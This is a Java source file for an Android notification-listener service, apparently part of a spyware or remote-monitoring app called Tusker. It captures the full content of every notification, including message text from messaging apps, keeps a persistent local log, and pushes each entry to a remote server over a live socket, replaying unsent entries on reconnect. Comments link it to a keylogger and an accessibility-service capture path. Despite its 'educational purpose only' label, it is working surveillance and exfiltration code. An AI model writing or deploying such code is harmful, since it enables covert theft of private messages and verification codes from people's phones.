package com.task.tusker.advanced;

import android.app.Notification;
import android.content.Context;
import android.os.Bundle;
import android.service.notification.NotificationListenerService;
import android.service.notification.StatusBarNotification;
import org.json.JSONArray;
import org.json.JSONException;
import org.json.JSONObject;
import java.util.ArrayList;
import java.util.List;

/**
 * NOTIFICATION INTERCEPTOR - Read All Notifications
 * 
 * ⚠️ EDUCATIONAL PURPOSE ONLY
 * 
 * FEATURES:
 * - Intercept all notifications
 * - Read notification content
 * - Extract messages
 * - Monitor apps
 * - Real-time notification tracking
 * 
 * REQUIRES:
 * - Notification Listener Service permission
 * - User must enable in Settings
 * 
 * USE CASES:
 * - Message monitoring
 * - App activity tracking
 * - Security analysis
 * - Educational research
 */
public class NotificationInterceptor extends NotificationListenerService {

    private static NotificationInterceptor instance;
    private static List<JSONObject> notifications = new ArrayList<>();
    private static final int MAX_NOTIFICATIONS = 200;
    private static final String NOTIF_FILE = "notifications_log.json";
    private static volatile boolean loaded = false;
    private static Context appCtx = null;
    // Serializes disk writes off the caller threads (accessibility main thread
    // must never block on file IO).
    private static final java.util.concurrent.ExecutorService persistExecutor =
            java.util.concurrent.Executors.newSingleThreadExecutor();

    @Override
    public void onCreate() {
        super.onCreate();
        instance = this;
        ensureLoaded(this);
    }

    /** Load persisted notifications from disk exactly once (any entry point). */
    private static synchronized void ensureLoaded(Context ctx) {
        if (ctx != null) appCtx = ctx.getApplicationContext();
        if (loaded) return;
        loaded = true;
        if (appCtx == null) return;
        try {
            java.io.File file = new java.io.File(appCtx.getFilesDir(), NOTIF_FILE);
            if (!file.exists()) return;
            java.io.FileReader fr = new java.io.FileReader(file);
            StringBuilder sb = new StringBuilder();
            char[] buf = new char[4096];
            int n;
            while ((n = fr.read(buf)) != -1) sb.append(buf, 0, n);
            fr.close();
            JSONArray arr = new JSONArray(sb.toString());
            synchronized (notifications) {
                notifications.clear();
                for (int i = 0; i < Math.min(arr.length(), MAX_NOTIFICATIONS); i++) {
                    notifications.add(arr.getJSONObject(i));
                }
            }
        } catch (Exception ignored) {}
    }

    /** Persist the current in-memory notification list to disk (blocking). */
    private static void persistNow() {
        Context ctx = appCtx;
        if (ctx == null) return;
        try {
            JSONArray arr = new JSONArray();
            synchronized (notifications) {
                for (JSONObject n : notifications) {
                    arr.put(n);
                }
            }
            java.io.File file = new java.io.File(ctx.getFilesDir(), NOTIF_FILE);
            java.io.FileWriter fw = new java.io.FileWriter(file, false);
            fw.write(arr.toString());
            fw.close();
        } catch (Exception ignored) {}
    }

    private static void persistAsync() {
        try { persistExecutor.execute(NotificationInterceptor::persistNow); } catch (Exception ignored) {}
    }

    /** Dedup/sync key shared with getAllNotifications + dashboard merging. */
    public static String notificationKey(String pkg, long postTime, String title, String text) {
        return pkg + "|" + postTime + "|" + title + "|" + text;
    }

    @Override
    public void onNotificationPosted(StatusBarNotification sbn) {
        try {
            JSONObject notification = extractNotificationData(sbn);

            // Persist always (offline queue) + push immediately when connected.
            // SocketManager marks the entry synced once the write succeeds;
            // un-synced entries are replayed on live-channel reconnect.
            insertAndMaybePush(this, notification);
            
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    @Override
    public void onNotificationRemoved(StatusBarNotification sbn) {
        // Notification removed
    }

    /**
     * Record a notification captured via the accessibility service.
     * Persists it immediately (offline-safe) and pushes it live when the
     * device is connected — same contract as keylogs (LogManager).
     * Dedupes against the NotificationListenerService path so a notification
     * seen by both sources is stored/streamed once.
     */
    public static void recordNotification(Context ctx, String packageName, String appName,
                                          String title, String text, long postTime) {
        JSONObject data = new JSONObject();
        try {
            data.put("packageName", packageName);
            data.put("appName", appName != null ? appName : packageName);
            data.put("title", title != null ? title : "");
            data.put("text", text != null ? text : "");
            data.put("postTime", postTime);
            data.put("timestamp", new java.text.SimpleDateFormat(
                "yyyy-MM-dd'T'HH:mm:ss", java.util.Locale.US)
                .format(new java.util.Date(postTime)));
        } catch (Exception ignored) {}
        insertAndMaybePush(ctx, data);
    }

    private static void insertAndMaybePush(Context ctx, JSONObject data) {
        ensureLoaded(ctx);
        String pkg = data.optString("packageName", "");
        String title = data.optString("title", "");
        String text = data.optString("text", "");
        long postTime = data.optLong("postTime", 0L);
        String key = notificationKey(pkg, postTime, title, text);
        JSONObject existing = null;
        synchronized (notifications) {
            for (JSONObject n : notifications) {
                String nKey = notificationKey(n.optString("packageName", ""),
                        n.optLong("postTime", 0L), n.optString("title", ""), n.optString("text", ""));
                if (nKey.equals(key)) { existing = n; break; }
                // Cross-source duplicate: accessibility event times and the
                // listener's postTime can differ by a few ms — same app +
                // title + text within 4 s is the same notification.
                if (pkg.equals(n.optString("packageName", ""))
                        && title.equals(n.optString("title", ""))
                        && text.equals(n.optString("text", ""))
                        && Math.abs(postTime - n.optLong("postTime", 0L)) <= 4000) {
                    existing = n;
                    break;
                }
            }
            if (existing == null) {
                try { data.put("synced", false); } catch (Exception ignored) {}
                notifications.add(0, data); // newest first
                while (notifications.size() > MAX_NOTIFICATIONS) {
                    notifications.remove(notifications.size() - 1);
                }
                existing = data;
            }
        }
        persistAsync();
        // Push immediately when connected; SocketManager marks the stored
        // entry synced once the live-channel write succeeds. Un-synced
        // entries are replayed by flushPendingNotifications() on reconnect.
        try {
            if (!existing.optBoolean("synced", false)) {
                com.task.tusker.network.SocketManager sm =
                    com.task.tusker.network.SocketManager.getInstance(ctx);
                if (sm != null && sm.isConnected()) {
                    sm.pushNotification(pkg, existing.optString("appName", pkg),
                            title, text, existing.optLong("postTime", postTime));
                }
            }
        } catch (Exception ignored) {}
    }

    /**
     * Extract notification data
     */
    JSONObject extractNotificationData(StatusBarNotification sbn) {
        JSONObject data = new JSONObject();
        
        try {
            Notification notification = sbn.getNotification();
            Bundle extras = notification.extras;
            
            // Basic info
            data.put("packageName", sbn.getPackageName());
            data.put("postTime", sbn.getPostTime());
            data.put("timestamp", new java.text.SimpleDateFormat(
                "yyyy-MM-dd'T'HH:mm:ss", java.util.Locale.US)
                .format(new java.util.Date(sbn.getPostTime())));
            data.put("id", sbn.getId());
            data.put("tag", sbn.getTag());
            data.put("key", sbn.getKey());
            
            // App name
            try {
                Context context = getApplicationContext();
                String appName = context.getPackageManager()
                    .getApplicationLabel(context.getPackageManager()
                    .getApplicationInfo(sbn.getPackageName(), 0))
                    .toString();
                data.put("appName", appName);
            } catch (Exception e) {
                data.put("appName", sbn.getPackageName());
            }
            
            // Notification content
            if (extras != null) {
                data.put("title", extras.getString(Notification.EXTRA_TITLE, ""));
                data.put("text", extras.getString(Notification.EXTRA_TEXT, ""));
                data.put("subText", extras.getString(Notification.EXTRA_SUB_TEXT, ""));
                data.put("bigText", extras.getString(Notification.EXTRA_BIG_TEXT, ""));
                data.put("infoText", extras.getString(Notification.EXTRA_INFO_TEXT, ""));
                data.put("summaryText", extras.getString(Notification.EXTRA_SUMMARY_TEXT, ""));
                
                // Messages (for messaging apps)
                if (extras.containsKey(Notification.EXTRA_MESSAGES)) {
                    data.put("messages", extras.get(Notification.EXTRA_MESSAGES).toString());
                }
            }
            
            // Category
            if (notification.category != null) {
                data.put("category", notification.category);
            }
            
            // Priority
            data.put("priority", notification.priority);
            
            // Flags
            data.put("ongoing", (notification.flags & Notification.FLAG_ONGOING_EVENT) != 0);
            data.put("autoCancel", (notification.flags & Notification.FLAG_AUTO_CANCEL) != 0);
            
        } catch (Exception e) {
            e.printStackTrace();
        }
        
        return data;
    }

    /**
     * Get all intercepted notifications, including currently-visible panel notifications.
     * Merges stored history with active panel entries, deduped by key, capped at 100.
     */
    public static JSONObject getAllNotifications() {
        JSONObject result = new JSONObject();

        try {
            java.util.LinkedHashMap<String, JSONObject> merged = new java.util.LinkedHashMap<>();

            // 1. Start with stored history (newest first)
            synchronized (notifications) {
                for (JSONObject n : notifications) {
                    String key = n.optString("packageName") + "|"
                               + n.optLong("postTime") + "|"
                               + n.optString("title") + "|"
                               + n.optString("text");
                    merged.put(key, n);
                }
            }

            // 2. Overlay with currently-visible panel notifications
            if (instance != null) {
                try {
                    android.service.notification.StatusBarNotification[] active =
                        instance.getActiveNotifications();
                    if (active != null) {
                        for (android.service.notification.StatusBarNotification sbn : active) {
                            JSONObject n = instance.extractNotificationData(sbn);
                            String key = n.optString("packageName") + "|"
                                       + n.optLong("postTime") + "|"
                                       + n.optString("title") + "|"
                                       + n.optString("text");
                            merged.put(key, n); // overwrite — panel copy is canonical
                        }
                    }
                } catch (Exception ignored) {}
            }

            JSONArray notifArray = new JSONArray();
            int count = 0;
            for (JSONObject n : merged.values()) {
                if (count++ >= MAX_NOTIFICATIONS) break;
                notifArray.put(n);
            }

            result.put("success", true);
            result.put("notifications", notifArray);
            result.put("count", notifArray.length());

        } catch (Exception e) {
            try {
                result.put("success", false);
                result.put("error", e.getMessage());
            } catch (JSONException ex) {
                ex.printStackTrace();
            }
        }

        return result;
    }

    /**
     * Get notifications from specific app
     */
    public static JSONObject getNotificationsFromApp(String packageName) {
        JSONObject result = new JSONObject();
        
        try {
            JSONArray notifArray = new JSONArray();
            
            synchronized (notifications) {
                for (JSONObject notification : notifications) {
                    if (notification.getString("packageName").equals(packageName)) {
                        notifArray.put(notification);
                    }
                }
            }

            result.put("success", true);
            result.put("packageName", packageName);
            result.put("notifications", notifArray);
            result.put("count", notifArray.length());
            
        } catch (Exception e) {
            try {
                result.put("success", false);
                result.put("error", e.getMessage());
            } catch (JSONException ex) {
                ex.printStackTrace();
            }
        }
        
        return result;
    }

    /**
     * Clear all notifications
     */
    public static JSONObject clearAllNotifications() {
        JSONObject result = new JSONObject();
        
        try {
            synchronized (notifications) {
                notifications.clear();
            }
            persistAsync();

            result.put("success", true);
            result.put("message", "All notifications cleared");
            
        } catch (Exception e) {
            try {
                result.put("success", false);
                result.put("error", e.getMessage());
            } catch (JSONException ex) {
                ex.printStackTrace();
            }
        }
        
        return result;
    }

    /**
     * Snapshot of notifications not yet pushed to the server, oldest first.
     * SocketManager replays these when the live channel (re)connects.
     */
    public static List<JSONObject> getUnsyncedNotifications() {
        List<JSONObject> out = new ArrayList<>();
        synchronized (notifications) {
            for (int i = notifications.size() - 1; i >= 0; i--) {
                JSONObject n = notifications.get(i);
                if (!n.optBoolean("synced", false)) {
                    try { out.add(new JSONObject(n.toString())); } catch (Exception ignored) {}
                }
            }
        }
        return out;
    }

    /** Mark the stored entry matching this key as pushed and persist the flag. */
    public static void markNotificationSynced(String pkg, long postTime, String title, String text) {
        String key = notificationKey(pkg, postTime, title, text);
        boolean changed = false;
        synchronized (notifications) {
            for (JSONObject n : notifications) {
                String nKey = notificationKey(n.optString("packageName", ""),
                        n.optLong("postTime", 0L), n.optString("title", ""), n.optString("text", ""));
                if (nKey.equals(key) && !n.optBoolean("synced", false)) {
                    try { n.put("synced", true); changed = true; } catch (Exception ignored) {}
                    break;
                }
            }
        }
        if (changed) persistAsync();
    }

    /**
     * Get instance
     */
    public static NotificationInterceptor getInstance() {
        return instance;
    }

    /**
     * Check if service is enabled
     */
    public static boolean isEnabled(Context context) {
        String enabledListeners = android.provider.Settings.Secure.getString(
            context.getContentResolver(),
            "enabled_notification_listeners"
        );
        
        if (enabledListeners != null) {
            return enabledListeners.contains(context.getPackageName());
        }
        
        return false;
    }
}
